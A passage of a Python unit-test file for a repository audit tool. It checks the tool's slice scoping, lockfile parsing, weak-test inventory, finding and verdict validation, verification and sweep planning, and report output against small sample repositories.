            self.assertEqual(code, 0, out)
            self.assertIn("no nearby duplicate candidates found", out)
        finally:
            repo.close()

    def test_understated_verdict_raises_severity_directly_and_enforces_bar_proof(self):
        repo = Repo(self.SAMPLE)
        try:
            repo.scope()
            repo.write("lead.txt", "MODE quick\nBAR B-1: no crash on first order (README.md:1)\nSCORE orders 7/10: S1-1 (-3)\nSUMMARY Crash on first order.\n")
            repo.write(
                "notes/S1.txt",
                """
                FILE src/orders.py: creates orders and refunds; checked None and negative amounts; S1-1
                FILE src/util.py: helper functions; checked arithmetic; clean
                FIND S1-1 src/orders.py:3 medium bug: total is None on first order
                CITE S1-1 src/orders.py:3: total = order.total + fee
                """,
            )
            # Missing SEVERITY -> NO SEVERITY
            repo.write(
                "verify/S1.txt",
                "VERDICT S1-1 Understated: actually crashes every first order\n"
                "SPOT src/orders.py: accurate: matches file\n"
                "SPOT src/util.py: accurate: matches file\n",
            )
            code, out = run(["check", str(repo.audit)], repo.root)
            self.assertEqual(code, 1)
            self.assertIn("NO SEVERITY  S1-1", out)

            # Raising to bar without PROOF or BARPOINT -> BAR UNPROVEN + BAR UNNAMED
            repo.write(
                "verify/S1.txt",
                "VERDICT S1-1 Understated: actually crashes every first order\n"
                "SEVERITY S1-1 bar: hits every new customer\n"
                "SPOT src/orders.py: accurate: matches file\n"
                "SPOT src/util.py: accurate: matches file\n",
            )
            code, out = run(["check", str(repo.audit)], repo.root)
            self.assertEqual(code, 1)
            self.assertIn("BAR UNPROVEN S1-1", out)
            self.assertIn("BAR UNNAMED  S1-1", out)

            # Lowering with Understated -> NOT HIGHER
            repo.write(
                "verify/S1.txt",
                "VERDICT S1-1 Understated: actually less serious\n"
                "SEVERITY S1-1 low: rare\n"
                "SPOT src/orders.py: accurate: matches file\n"
                "SPOT src/util.py: accurate: matches file\n",
            )
            code, out = run(["check", str(repo.audit)], repo.root)
            self.assertEqual(code, 1)
            self.assertIn("NOT HIGHER   S1-1", out)

            # Full valid Understated to bar with PROOF + BARPOINT -> PASS and report shows "raised from medium"
            repo.write(
                "verify/S1.txt",
                "VERDICT S1-1 Understated: ran in temp copy and every first order crashes\n"
                "SEVERITY S1-1 bar: crashes every new customer\n"
                "PROOF S1-1: python3 -c 'create_order()' raised TypeError\n"
                "BARPOINT S1-1 B-1: crashes on first order\n"
                "SPOT src/orders.py: accurate: matches file\n"
                "SPOT src/util.py: accurate: matches file\n",
            )
            code, out = run(["check", str(repo.audit)], repo.root)
            self.assertEqual(code, 0, out)
            code, out = run(["report", str(repo.audit)], repo.root)
            self.assertEqual(code, 0, out)
            report_text = (repo.audit / "REPORT.md").read_text()
            self.assertIn("## At the release bar (1)", report_text)
            self.assertIn("Understated, raised from medium", report_text)
        finally:
            repo.close()

    def test_verify_plan_write_inputs_excludes_flow_file_notes_from_slice_spot_checks(self):
        repo = Repo(self.SAMPLE)
        try:
            repo.scope()
            repo.write(
                "notes/S1.txt",
                """
                FILE src/orders.py: slice note covering create_order and refund; checked None and negative amounts
                FILE src/util.py: slice note covering double helper; clean
                FIND S1-1 src/orders.py:3 high bug: total is None
                CITE S1-1 src/orders.py:3: total = order.total + fee
                """,
            )
            repo.write(
                "notes/F1.txt",
                "FILE src/orders.py: narrow flow-only note mentioning refund path only\n",
            )
            code, out = run(["verify-plan", str(repo.audit), "--write-inputs"], repo.root)
            self.assertEqual(code, 0, out)
            s1_input = (repo.audit / "inputs/S1.txt").read_text()
            self.assertIn("slice note covering create_order", s1_input)
            self.assertNotIn("narrow flow-only note", s1_input)
        finally:
            repo.close()

    def test_hotspots_exclude_docs_tests_styles_and_configs_when_source_files_exist(self):
        files = {
            **{f"src/m{i}.py": "x = 1\n" * 30 for i in range(5)},
            "docs/CHANGELOG.md": "# log\n" * 80,
            "tests/app.test.py": "assert True\n" * 80,
            "src/styles.css": "body { color: red; }\n" * 80,
            "package.json": '{"name": "app"}\n' * 10,
            ".github/workflows/ci.yml": "name: CI\n" * 40,
        }
        repo = Repo(files)
        try:
            for n in range(5):
                repo.commit(
                    {
                        "docs/CHANGELOG.md": f"# rev {n}\n" + "# log\n" * 80,
                        "tests/app.test.py": f"# rev {n}\n" + "assert True\n" * 80,
                        "src/styles.css": f"/* rev {n} */\n" + "body { color: red; }\n" * 80,
                        "package.json": f'{{"name": "app", "v": {n}}}\n',
                        ".github/workflows/ci.yml": f"# rev {n}\n" + "name: CI\n" * 40,
                    }
                )
            repo.commit({"src/m0.py": "# changed\n" + "x = 1\n" * 30})
            code, out = repo.scope()
            self.assertEqual(code, 0, out)
            rows = [r.split("\t") for r in (repo.audit / "scope.tsv").read_text().splitlines() if r.startswith("S")]
            hot_paths = [r[1] for r in rows if len(r) > 4 and r[4] == "hot"]
            self.assertEqual(hot_paths, ["src/m0.py"])
        finally:
            repo.close()

    def test_migration_snapshots_are_excluded_by_default(self):
        repo = Repo(
            {
                "src/app.ts": "export const x = 1;\n",
                "packages/db/migrations/0001_init/snapshot.json": '{"version": "7"}\n',
                "packages/db/migrations/meta/0000_snapshot.json": '{"version": "7"}\n',
            }
        )
        try:
            code, out = repo.scope()
            self.assertEqual(code, 0, out)
            rows = {r.split("\t")[1]: r.split("\t") for r in (repo.audit / "scope.tsv").read_text().splitlines() if "\t" in r and not r.startswith("slice")}
            self.assertEqual(rows["packages/db/migrations/0001_init/snapshot.json"][0], "excluded")
            self.assertEqual(rows["packages/db/migrations/0001_init/snapshot.json"][4], "migration snapshot")
            self.assertEqual(rows["packages/db/migrations/meta/0000_snapshot.json"][0], "excluded")
        finally:
            repo.close()

    def test_large_repo_absorbs_direct_folder_files_and_separates_test_slices(self):
        files = {
            **{f"packages/api/src/m{i}.ts": "export const x = 1;\n" * 60 for i in range(4)},
            "packages/api/package.json": '{"name": "api"}\n',
            "packages/api/tsconfig.json": '{"compilerOptions": {}}\n',
            **{f"packages/api/test/m{i}.test.ts": "test('x', () => {});\n" * 60 for i in range(3)},
        }
        repo = Repo(files)
        try:
            code, out = repo.scope("--max-lines", "150")
            self.assertEqual(code, 0, out)
            rows = [r.split("\t") for r in (repo.audit / "scope.tsv").read_text().splitlines() if r.startswith("S")]
            by_slice = {}
            for s, path, lines, *_ in rows:
                by_slice.setdefault(s, []).append((path, int(lines)))
            # package.json + tsconfig.json (2 lines total) are absorbed into an api src slice rather than a 2-line slice.
            self.assertFalse(any(sum(l for _, l in items) < 10 for items in by_slice.values()), by_slice)
            # Test files are packed into their own [tests] slice(s) at 2x max_lines.
            self.assertIn("[tests]", out)
            self.assertIn("estimated subagents", out)
        finally:
            repo.close()

    def test_verify_plan_packs_small_medium_slices_and_shards_oversized_owners(self):
        repo = Repo(
            {
                "src/a.py": ORDERS,
                "src/b.py": ORDERS,
                "src/c.py": ORDERS,
            }
        )
        try:
            repo.scope("--max-lines", "10")
            repo.write(
                "notes/S1.txt",
                "FILE src/a.py: orders and refunds helper module; checked fee and refund\n"
                "FIND S1-1 src/a.py:3 medium bug: total can be None\nCITE S1-1 src/a.py:3: total = order.total + fee\n",
            )
            repo.write(
                "notes/S2.txt",
                "FILE src/b.py: second orders helper module; checked fee and refund\n"
                "FIND S2-1 src/b.py:3 medium bug: total can be None\nCITE S2-1 src/b.py:3: total = order.total + fee\n",
            )
            repo.write(
                "notes/S3.txt",
                "FILE src/c.py: third orders helper module; checked fee and refund\n"
                "FIND S3-1 src/c.py:3 high bug: total can be None\nCITE S3-1 src/c.py:3: total = order.total + fee\n",
            )
            code, out = run(["verify-plan", str(repo.audit), "--verify-size", "3", "--write-inputs"], repo.root)
            self.assertEqual(code, 0, out)
            self.assertIn("verify-1 (S1 S2 S3): one verifier for 3 at medium or above: S1-1 S2-1 S3-1", out)
            v1 = (repo.audit / "inputs/verify-1.txt").read_text()
            self.assertIn("FIND S1-1", v1)
            self.assertIn("FIND S2-1", v1)
            self.assertIn("FIND S3-1", v1)
            # Oversized single owner (> 2 * verify_size) shards cleanly.
            repo.write(
                "notes/F1.txt",
                "\n".join(
                    f"FIND F1-{i} src/a.py:3 medium bug: issue {i}\nCITE F1-{i} src/a.py:3: total = order.total + fee"
                    for i in range(1, 8)
                )
                + "\n",
            )
            code, out = run(["verify-plan", str(repo.audit), "--verify-size", "3", "--write-inputs"], repo.root)
            self.assertEqual(code, 0, out)
            self.assertIn("F1-1: one verifier for 3 at medium or above:", out)
            self.assertIn("F1-2: one verifier for 3 at medium or above:", out)
            self.assertIn("F1-3: one verifier for 1 at medium or above:", out)
        finally:
            repo.close()

    def test_sweep_plan_defaults_to_bar_high_gate_bar_only_quick_empty_and_cumulative_flags(self):
        repo = Repo(self.SAMPLE)
        try:
            repo.scope()
            repo.write(
                "notes/S1.txt",
                """\
                FIND S1-1 src/orders.py:3 bar bug: total is None
                CITE S1-1 src/orders.py:3: total = order.total + fee
                FIND S1-2 src/orders.py:8 high bug: refund over total
                CITE S1-2 src/orders.py:8: if amount > order.total:
                FIND S1-3 src/orders.py:10 medium bug: negative refund
                CITE S1-3 src/orders.py:10: return order.total - amount
                FIND S1-4 src/util.py:1 low readability: missing docstring
                CITE S1-4 src/util.py:1: def double(x):
                FIND S1-5 src/util.py:2 nit readability: vague helper
                CITE S1-5 src/util.py:2: return x + x
                """,
            )
            repo.write(
                "verify/S1.txt",
                """\
                VERDICT S1-1 Confirmed: reproduces in temp copy
                VERDICT S1-2 Confirmed: allows negative amount
                VERDICT S1-3 Confirmed: allows negative refund
                VERDICT S1-4 Confirmed: no docstring
                VERDICT S1-5 Confirmed: nit style
                """,
            )
            repo.write("lead.txt", "MODE standard\n")
            code, out = run(["sweep-plan", str(repo.audit), "--batch-size", "1", "--write-inputs"], repo.root)
            self.assertEqual(code, 0, out)
            self.assertIn("SWEEP-1: 1 findings: S1-1", out)
            self.assertIn("SWEEP-2: 1 findings: S1-2", out)
            self.assertNotIn("S1-3", out)
            self.assertNotIn("S1-4", out)
            self.assertIn("FIND S1-1", (repo.audit / "inputs/SWEEP-1.txt").read_text())
            self.assertIn("VERDICT S1-1 Confirmed", (repo.audit / "inputs/SWEEP-1.txt").read_text())
            # Opt-in --include-medium adds medium; --include-low cumulatively adds medium+low (no gap).
            code, out = run(["sweep-plan", str(repo.audit), "--batch-size", "5", "--include-medium"], repo.root)
            self.assertIn("S1-1 S1-2 S1-3", out)
            self.assertNotIn("S1-4", out)
            code, out = run(["sweep-plan", str(repo.audit), "--batch-size", "5", "--include-low"], repo.root)
            self.assertIn("S1-1 S1-2 S1-3 S1-4", out)
            self.assertNotIn("S1-5", out)
            # Gate and Quick modes skip sweeps by default (2-wave fast gate); opt-in flags still work.
            repo.write("lead.txt", "MODE gate\n")
            code, out = run(["sweep-plan", str(repo.audit), "--batch-size", "5"], repo.root)
            self.assertIn("nothing left to sweep", out)
            repo.write("lead.txt", "MODE quick\n")
            code, out = run(["sweep-plan", str(repo.audit), "--batch-size", "5"], repo.root)
            self.assertIn("nothing left to sweep", out)
            # Existing notes/SWEEP-1.txt causes next standard sweep-plan to start at SWEEP-2 (no overwrite).
            repo.write("lead.txt", "MODE standard\n")
            repo.write("notes/SWEEP-1.txt", "SWEPT S1-2: grep -> none\n")
            code, out = run(["sweep-plan", str(repo.audit), "--batch-size", "5"], repo.root)
            self.assertIn("SWEEP-2: 1 findings: S1-1", out)
        finally:
            repo.close()

    def test_v2_runtime_only_scope_global_spot_cap_orphan_merge_pnpm_yarn_tsconfig_and_weak_tests(self):
        files = {
            "pnpm-lock.yaml": (
                "lockfileVersion: '9.0'\n"
                "packages:\n"
                "  tiny-helper@1.0.0:\n"
                "    resolution: {integrity: sha512-x}\n"
                "  sub-dep@1.0.0:\n"
                "    resolution: {integrity: sha512-y}\n"
                "  leaf-dep@1.0.0:\n"
                "    resolution: {integrity: sha512-z}\n"
                "snapshots:\n"
                "  tiny-helper@1.0.0:\n"
                "    dependencies:\n"
                "      sub-dep: 1.0.0\n"
                "  sub-dep@1.0.0:\n"
                "    dependencies:\n"
                "      leaf-dep: 1.0.0\n"
                "  leaf-dep@1.0.0: {}\n"
            ),
            "packages/core/package.json": '{"name": "@demo/core", "dependencies": {"tiny-helper": "^1.0.0"}}\n',
            # Real-world tsconfig.json with "@/*" BEFORE "include": ["src/**/*"] (tests string-aware comment stripping!).
            "packages/core/tsconfig.json": (
                '{\n'
                '  // jsonc comment\n'
                '  "compilerOptions": {\n'
                '    "paths": {\n'
                '      "@/*": ["./src/*"]\n'
                '    }\n'
                '  },\n'
                '  "include": ["src/**/*"]\n'
                '}\n'
            ),
            "packages/core/controller/package.json": '{"main": "../dist/controller.js"}\n',
            "packages/core/src/unused.ts": "export const unusedVal = 99;\n",
            "packages/core/src/tax.ts": (
                'import { helper } from "tiny-helper";\n'
                '// import { unusedVal } from "./unused";\n'
                'export const calcTax = () => helper();\n'
                + ("export const padA = 1;\n" * 15)
            ),
            "packages/core/src/billing.ts": (
                'import { calcTax } from "@/tax";\n'
                'export const bill = () => calcTax();\n'
                + ("export const padB = 2;\n" * 15)
            ),
            "packages/core/src/locales/detect.ts": "export const detectLocale = (h: string) => h.slice(0, 2);\n",
            "packages/core/src/locales/en/messages.json": '{"hello": "Hello"}\n',
            "packages/small/src/small.ts": "export const smallPkg = 1;\n",
            "packages/core/test/tax.test.ts": (
                'import { vi, test, expect } from "vitest";\n'
                'vi.mock("../src/tax");\n'
                'test.skip("skipped case", () => { expect(1).toBe(1); });\n'
                'test("playwright style ok", async ({ page }) => { await expect(page).toBeTruthy(); });\n'
                'test("expr arrow ok", () => expect(1).toEqual({ a: 1 }));\n'
                'test("no assertion body", () => { const unexpected = 1 + 2; console.log(unexpected); });\n'
            ),
            "tests/test_billing.py": (
                'import pytest\n'
                'async def test_async_with_doc():\n'
                '    """\n'
                'col-0 line inside docstring\n'
                '    """\n'
                '    assert await fetch() == 1\n'
                'def test_empty_py():\n'
                '    # assert False\n'
                '    x = 1 + 1\n'
            ),
            "docs/design/0.1.0/mockup.html": "<html>old mockup</html>\n",
            ".changeset/rel.md": "---\n---\nchange\n",
        }
        for i in range(20):
            files[f"packages/core/src/m{i:02d}.ts"] = f"export const m{i} = {i};\n" * 12
        repo = Repo(files)
        try:
            code, out = repo.scope("--runtime-only", "--max-lines", "40")
            self.assertEqual(code, 0, out)
            scope_txt = (repo.audit / "scope.tsv").read_text()
            self.assertIn("# repo ", scope_txt)
            self.assertIn("excluded\tdocs/design/0.1.0/mockup.html", scope_txt)
            self.assertIn("excluded\t.changeset/rel.md", scope_txt)
            self.assertIn("excluded\tpackages/core/test/tax.test.ts", scope_txt)
            self.assertIn("excluded\tpackages/core/src/locales/en/messages.json", scope_txt)
            # Runtime localization logic (detect.ts) stays INCLUDED under --runtime-only.
            self.assertNotIn("excluded\tpackages/core/src/locales/detect.ts", scope_txt)
            # Tiny 1-line child-folder package.json absorbed into packages/core slice, while packages/small stays separate!
            ctrl_row = next(r for r in scope_txt.splitlines() if "packages/core/controller/package.json" in r)
            ctrl_slice = ctrl_row.split("\t")[0]
            same_slice_rows = [r for r in scope_txt.splitlines() if r.startswith(f"{ctrl_slice}\t")]
            self.assertGreater(len(same_slice_rows), 1, scope_txt)
            small_row = next(r for r in scope_txt.splitlines() if "packages/small/src/small.ts" in r)
            small_slice = small_row.split("\t")[0]
            small_slice_paths = [r.split("\t")[1] for r in scope_txt.splitlines() if r.startswith(f"{small_slice}\t")]
            self.assertTrue(all(p.startswith("packages/small/") for p in small_slice_paths), small_slice_paths)
            # Global spot check cap (<= 15 even on many slices).
            self.assertLessEqual(len(repo.spots()), 15)
            # pnpm-lock.yaml transitive closure size (3: tiny-helper -> sub-dep -> leaf-dep) + real weak-test checks.
            inv = (repo.audit / "inventory.md").read_text()
            self.assertIn("| packages/core/package.json | dependencies | tiny-helper | packages/core/src/tax.ts | 1 | 3 |", inv)
            self.assertIn("[self-mock] `packages/core/test/tax.test.ts:2`", inv)
            self.assertIn("[skipped] `packages/core/test/tax.test.ts:3`", inv)
            self.assertIn("[no-assert] `packages/core/test/tax.test.ts:6`", inv)
            self.assertNotIn("playwright style ok", inv)
            self.assertNotIn("expr arrow ok", inv)
            # Python async def + docstring with col-0 line is NOT flagged; commented `# assert` IS flagged as no-assert.
            self.assertNotIn("test_async_with_doc", inv)
            self.assertIn("[no-assert] `tests/test_billing.py:7`: test_empty_py()", inv)
            # Non-hollow tsconfig @/* alias check: tax.ts IS imported by billing.ts (so NOT listed in unimported files),
            # and commented import of real file unused.ts did NOT hide unused.ts from unimported files!
            unimported_section = inv.split("## Source files no file imports")[1].split("## Tests with the same body")[0]
            self.assertNotIn("packages/core/src/tax.ts", unimported_section)
            self.assertIn("packages/core/src/unused.ts", unimported_section)
        finally:
            repo.close()

    def test_yarn_berry_lock_parser_and_verify_plan_no_overwrite(self):
        sys.path.insert(0, str(SCRIPT.parent))
        try:
            import inventory
            yarn_text = (
                '"@scope/pkg@npm:^1.0.0, @scope/pkg@npm:^1.2.0":\n'
                '  version: 1.2.3\n'
                '  dependencies:\n'
                '    "sub-lib": "npm:^2.0.0"\n'
                '    \n'
                '"sub-lib@npm:>=2.0.0, <3.0.0":\n'
                '  version: 2.1.0\n'
            )
            graph = inventory.parse_yarn_lock(yarn_text)
            self.assertIn("@scope/pkg", graph)
            self.assertIn("sub-lib", graph["@scope/pkg"]["deps"])
            self.assertEqual(inventory.graph_closure(graph, "@scope/pkg"), 2)
        finally:
            if str(SCRIPT.parent) in sys.path:
                sys.path.remove(str(SCRIPT.parent))
        repo = Repo(self.SAMPLE)
        try:
            repo.scope()
            repo.write(
                "notes/S1.txt",
                "FIND S1-1 src/orders.py:3 high bug: bug one\nCITE S1-1 src/orders.py:3: total = order.total + fee\n",
            )
            repo.write(
                "notes/S2.txt",
                "FIND S2-1 src/util.py:1 high bug: bug two\nCITE S2-1 src/util.py:1: def double(x):\n",
            )
            repo.write("verify/verify-1.txt", "# already verified earlier\n")
            code, out = run(["verify-plan", str(repo.audit)], repo.root)
            self.assertEqual(code, 0, out)
            self.assertIn("verify-2 (S1 S2):", out)
        finally:
            repo.close()

    def test_bun_store_workspace_prefix_unversioned_scoped_and_line_ranges(self):
        long_file = "\n".join(f"line_{i} = {i}" for i in range(1, 25)) + "\n"
        repo = Repo({"src/app.py": long_file})
        try:
            # Install a Bun-store scoped package and a workspace package (untracked under node_modules/).
            bun_pkg = repo.root / "node_modules/.bun/@scope+lib@1.2.3+abc123/node_modules/@scope/lib"
            (bun_pkg / "dist").mkdir(parents=True)
            (bun_pkg / "package.json").write_text('{"name": "@scope/lib", "version": "1.2.3"}\n', encoding="utf-8")
            (bun_pkg / "dist/mod.js").write_text("export function run() {\n  return 42;\n}\n", encoding="utf-8")

            ws_pkg = repo.root / "packages/api/node_modules/helper"
            (ws_pkg / "lib").mkdir(parents=True)
            (ws_pkg / "package.json").write_text('{"name": "helper", "version": "2.0.0"}\n', encoding="utf-8")
            (ws_pkg / "lib/x.js").write_text("export const ok = true;\n", encoding="utf-8")

            repo.scope()
            repo.write("lead.txt", "MODE quick\nBAR default\nAREA app ready strong: clean\nSUMMARY Ok.\n")
            repo.write(
                "notes/S1.txt",
                """\
                FILE src/app.py: twenty-four lines of numbered assignments; checked lines 1-24; S1-1 S1-2
                FIND S1-1 src/app.py:1 high bug: range citation and bun library citations
                CITE S1-1 src/app.py:1-20: line_15 = 15
                CITE S1-1 @scope/lib@1.2.3 dist/mod.js:2: return 42;
                CITE S1-1 @scope/lib@1.2.3 node_modules/.bun/@scope+lib@1.2.3+abc123/node_modules/@scope/lib/dist/mod.js:2: return 42;
                CITE S1-1 helper@2.0.0 packages/api/node_modules/helper/lib/x.js:1: export const ok = true;
                FIX S1-1: fix it
                """,
            )
            repo.write("verify/S1.txt", "VERDICT S1-1 Confirmed: verified range and installed bun/workspace libs\n")
            code, out = repo.check()
            self.assertEqual(code, 0, out)
            self.assertNotIn("UNCHECKED", out)

            # Out-of-range citation, unbounded/inverted range, wrong quote in installed Bun package, and unversioned scoped package all fail.
            repo.write(
                "notes/S1.txt",
                """\
                FILE src/app.py: twenty-four lines of numbered assignments; checked lines 1-24; S1-1 S1-2 S1-3 S1-4
                FIND S1-1 src/app.py:1 high bug: out-of-range
                CITE S1-1 src/app.py:1-5: line_15 = 15
                FIND S1-2 src/app.py:2 high bug: wrong bun quote
                CITE S1-2 @scope/lib@1.2.3 dist/mod.js:2: return 999;
                FIND S1-3 src/app.py:3 high bug: unversioned scoped lib
                CITE S1-3 @scope/lib dist/mod.js:2: return 42;
                FIND S1-4 src/app.py:1 high bug: unbounded range bypass
                CITE S1-4 src/app.py:1-99999: line_15 = 15
                """,
            )
            code, out = run(["check", "--pre-verify", str(repo.audit)], repo.root)
            self.assertEqual(code, 1, out)
            self.assertIn("not 1-5", out)
            self.assertIn("BAD CITE     S1-2 @scope/lib@1.2.3 dist/mod.js:2: that text isn't in the file", out)
            self.assertIn("BAD CITE     S1-3 @scope/lib dist/mod.js:2: no such file", out)
            self.assertIn("wider than 30 lines", out)
            self.assertNotIn("UNCHECKED    @scope/lib dist/mod.js", out)
            self.assertNotIn("NO VERDICT", out)
            # verify-plan also warns on unverified BAD CITE lines.
            code, vout = run(["verify-plan", str(repo.audit)], repo.root)
            self.assertEqual(code, 0, vout)
            self.assertIn("failed quote check", vout)
        finally:
            repo.close()

    def test_slices_summary_pre_verify_cross_file_dedupe_sweep_default_and_area_id_shape(self):
        repo = Repo(self.SAMPLE)
        try:
            repo.scope()
            code, out = run(["slices", str(repo.audit)], repo.root)
            self.assertEqual(code, 0, out)
            self.assertIn("S1 [hotspot] (2 files,", out)
            self.assertIn("src/orders.py", out)

            # Cross-file CITE overlap: S1-1 on src/orders.py and S2-1 on src/util.py both cite src/orders.py.
            notes_lines = [
                "FILE src/orders.py: orders and refunds; checked None and negative amounts; S1-1",
                "FILE src/util.py: numeric helpers; checked inputs; S1-2",
                "FIND S1-1 src/orders.py:3 bar bug: total can be None",
                "CITE S1-1 src/orders.py:3: total = order.total + fee",
                "BARPOINT S1-1 B-1: crashes first order",
                "FIND S1-2 src/util.py:2 high bug: callers pass None total into orders",
                "CITE S1-2 src/orders.py:3: total = order.total + fee",
                "CITE S1-2 src/util.py:2: return x + x",
            ]
            # Add 10 more high findings to verify sweep-plan defaults to 10/batch (12 -> 2 batches).
            for i in range(3, 13):
                notes_lines.append(f"FIND S1-{i} src/orders.py:8 high bug: high issue {i}")
                notes_lines.append(f"CITE S1-{i} src/orders.py:8: if amount > order.total:")
            repo.write("notes/S1.txt", "\n".join(notes_lines) + "\n")

            code, out = run(["check", "--pre-verify", str(repo.audit)], repo.root)
            self.assertEqual(code, 0, out)
            self.assertIn("PRE-VERIFY PASS", out)

            code, out = run(["dedupe-candidates", str(repo.audit)], repo.root)
            self.assertEqual(code, 0, out)
            self.assertIn("Cross-file citation overlaps:", out)
            self.assertIn("S1-1", out)
            self.assertIn("S1-2", out)

            verdicts = [
                "VERDICT S1-1 Confirmed: crashes on None",
                "PROOF S1-1: python3 repro -> TypeError",
            ] + [f"VERDICT S1-{i} Confirmed: verified issue {i}" for i in range(2, 13)]
            repo.write("verify/S1.txt", "\n".join(verdicts) + "\n")
            repo.write("lead.txt", "MODE standard\nBAR B-1: no crash (README.md:1)\nAREA orders blocked solid: S1-1 S1A-99 T-99\nSUMMARY Blocked.\n")

            # Typo'd hotspot ID S1A-99 and tool ID T-99 must be caught by AREA REASON!
            code, out = repo.check()
            self.assertEqual(code, 1, out)
            self.assertIn("AREA REASON  orders: S1A-99 isn't a finding", out)
            self.assertIn("AREA REASON  orders: T-99 isn't a finding", out)

            # sweep-plan defaults to 10 findings per batch -> 12 findings split into SWEEP-1 (10) and SWEEP-2 (2).
            code, out = run(["sweep-plan", str(repo.audit)], repo.root)
            self.assertEqual(code, 0, out)
            self.assertIn("SWEEP-1: 10 findings:", out)
            self.assertIn("SWEEP-2: 2 findings:", out)

            # summary lists bar and high findings cleanly, and --all / --sev work.
            code, out = run(["summary", str(repo.audit)], repo.root)
            self.assertEqual(code, 0, out)
            self.assertIn("=== BAR (1) ===", out)
            self.assertIn("S1-1 [B-1] [Confirmed]", out)
            self.assertIn("=== HIGH (11) ===", out)
            code, out = run(["summary", str(repo.audit), "--sev", "bar"], repo.root)
            self.assertEqual(code, 0, out)
            self.assertIn("=== BAR (1) ===", out)
            self.assertNotIn("=== HIGH", out)
            code, out = run(["summary", str(repo.audit), "--all"], repo.root)
            self.assertEqual(code, 0, out)
            self.assertIn("=== HIGH (11) ===", out)
        finally:
            repo.close()

    def test_inventory_regex_weak_tests_unimported_refs_reexports_css_and_bun_lock(self):
        files = {
            "bun.lock": (
                "{\n"
                '  "lockfileVersion": 1,\n'
                '  "packages": {\n'
                '    "icon-lib": ["icon-lib@1.0.0", "", { "dependencies": { "sub-icon": "^1.0.0" } }, "sha512-x",],\n'
                '    "sub-icon": ["sub-icon@1.0.0", "", {}, "sha512-y",],\n'
                '    "css-lib": ["css-lib@1.0.0", "", {}, "sha512-z",],\n'
                "  },\n"
                "}\n"
            ),
            "packages/ui/package.json": (
                '{"name": "@demo/ui", "dependencies": {"icon-lib": "^1.0.0", "css-lib": "^1.0.0", "lazy-lib": "^1.0.0"}}\n'
            ),
            "packages/ui/src/icons.ts": 'export { Star, Heart, Check, X } from "icon-lib";\n',
            "packages/ui/src/lazy.ts": 'export const load = () => import("lazy-lib");\n',
            "packages/ui/src/theme.css": '@import "css-lib";\n.btn { color: red; }\n',
            "packages/ui/src/test-helper.ts": "export const makeFixture = () => ({ ok: true });\n",
            "packages/ui/src/routes/home.tsx": "export const Home = () => null;\n",
            "packages/ui/src/routeTree.gen.ts": (
                "// @generated\n"
                'import { Home } from "./routes/home";\n'
                "export const routes = [Home];\n"
            ),
            "packages/ui/src/truly-unused.ts": "export const deadValue = 123;\n",
            "packages/ui/src/regex.test.ts": (
                'import { it, expect } from "vitest";\n'
                'import { makeFixture } from "./test-helper";\n'
                'it("regex braces do not truncate test body", () => {\n'
                '  const bad = /\\{\\{[^}]+\\}\\}/u.test("{{x}}");\n'
                '  const fx = makeFixture();\n'
                '  expect({ bad, ok: fx.ok }).toStrictEqual({ bad: true, ok: true });\n'
                '});\n'
                'it("actually missing assertion", () => {\n'
                '  const x = makeFixture();\n'
                '  console.log(x);\n'
                '});\n'
            ),
        }
        for i in range(10):
            files[f"packages/ui/src/m{i}.ts"] = f'import {{ Star }} from "./icons"; export const v{i} = Star;\n'
        repo = Repo(files)
        try:
            code, out = repo.scope("--runtime-only")
            self.assertEqual(code, 0, out)
            inv = (repo.audit / "inventory.md").read_text()
            # icon-lib re-exports 4 symbols (>3 -> filtered out of single-use noise) and css-lib is found via theme.css (not "none").
            self.assertNotIn("| icon-lib |", inv)
            self.assertIn("| css-lib | packages/ui/src/theme.css | 1 | 1 |", inv)
            # lazy-lib dynamic import counts as 1 use (not 0).
            self.assertIn("| lazy-lib | packages/ui/src/lazy.ts | 1 |", inv)
            # test-helper.ts (imported by excluded test) & routes/home.tsx (imported by generated routeTree.gen.ts) aren't dead!
            unimported_sec = inv.split("## Source files no file imports")[1].split("## Tests with the same body")[0]
            self.assertNotIn("test-helper.ts", unimported_sec)
            self.assertNotIn("routes/home.tsx", unimported_sec)
            self.assertIn("truly-unused.ts", unimported_sec)
            # Regex literal test has expect() -> NOT flagged; actually missing assertion IS flagged!
            weak_sec = inv.split("## Potentially weak or skipped tests")[1]
            self.assertNotIn("regex braces do not truncate test body", weak_sec)
            self.assertIn("actually missing assertion", weak_sec)
        finally:
            repo.close()

    def test_hotspots_stratify_across_monorepo_packages_and_prior_skips_nits(self):
        # 14 high-churn UI files + 6 lower-churn core files = 20 files -> hot_count = 2.
        # Global ranking would put both hotspots in apps/web; stratification guarantees packages/core gets one.
        files = {}
        for i in range(14):
            files[f"apps/web/src/page{i:02d}.ts"] = f"export const p{i} = {i};\n" * 40
        for i in range(6):
            files[f"packages/core/src/billing{i:02d}.ts"] = f"export const b{i} = {i};\n" * 20
        repo = Repo(files)
        try:
            for n in range(4):
                repo.commit({
                    "apps/web/src/page00.ts": f"// r{n}\n" + "export const p0 = 0;\n" * 40,
                    "apps/web/src/page01.ts": f"// r{n}\n" + "export const p1 = 1;\n" * 40,
                })
            repo.commit({"packages/core/src/billing00.ts": "// core change\n" + "export const b0 = 0;\n" * 20})
            code, out = repo.scope()
            self.assertEqual(code, 0, out)
            hot_paths = {
                r.split("\t")[1]
                for r in (repo.audit / "scope.tsv").read_text().splitlines()
                if r.startswith("S") and r.split("\t")[4] == "hot"
            }
            self.assertIn("packages/core/src/billing00.ts", hot_paths, hot_paths)
            self.assertTrue(any(p.startswith("apps/web/") for p in hot_paths), hot_paths)

            # write_prior excludes nit findings while retaining low+.
            old = repo.audit
            repo.write(
                "notes/S1.txt",
                "FIND S1-1 packages/core/src/billing00.ts:1 nit readability: minor nit\n"
                "FIND S1-2 packages/core/src/billing00.ts:2 medium bug: real bug\n",
            )
            repo.commit({"packages/core/src/billing00.ts": "// v2\n" + "export const b0 = 2;\n" * 20})
            repo.audit = repo.root / "audits" / "followup"
            code, out = repo.scope("--since", str(old))
            self.assertEqual(code, 0, out)
            prior = (repo.audit / "prior.tsv").read_text()
            self.assertNotIn("S1-1", prior)
            self.assertIn("S1-2", prior)
        finally:
            repo.close()

    def test_jsx_closing_self_closing_tags_python_runtime_only_unimported_and_bun_2tuple(self):
        files = {
            "bun.lock": (
                "{\n"
                '  "lockfileVersion": 1,\n'
                '  "packages": {\n'
                '    "git-dep": ["git-dep@github:org/repo#abc", { "dependencies": { "sub-git": "^1.0.0" } }],\n'
                '    "sub-git": ["sub-git@1.0.0", "", {}, "sha512-x"],\n'
                "  },\n"
                "}\n"
            ),
